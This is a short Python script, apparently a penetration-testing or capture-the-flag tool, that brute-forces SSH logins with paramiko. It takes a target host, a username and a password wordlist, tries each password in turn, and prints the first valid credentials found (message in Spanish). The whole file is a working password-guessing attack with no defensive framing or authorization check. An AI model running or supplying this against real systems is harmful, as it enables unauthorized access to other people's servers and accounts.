#!/usr/bin/env python3
import paramiko
import argparse

parser = argparse.ArgumentParser()
parser.add_argument('-H', '--host', required=True)
parser.add_argument('-u', '--username', required=True)
parser.add_argument('-w', '--wordlist', required=True)

args = parser.parse_args()

hostname = args.host
username = args.username
wordlist = args.wordlist

with open(wordlist, 'r') as f:
	for passwd in f:
		passwd = passwd.strip()

		client = paramiko.SSHClient()
		client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

		try:
			client.connect(hostname=hostname, username=username, password=passwd)
			print(f"[+] Credenciales validas: {username}:{passwd}")
			break
		except:
			pass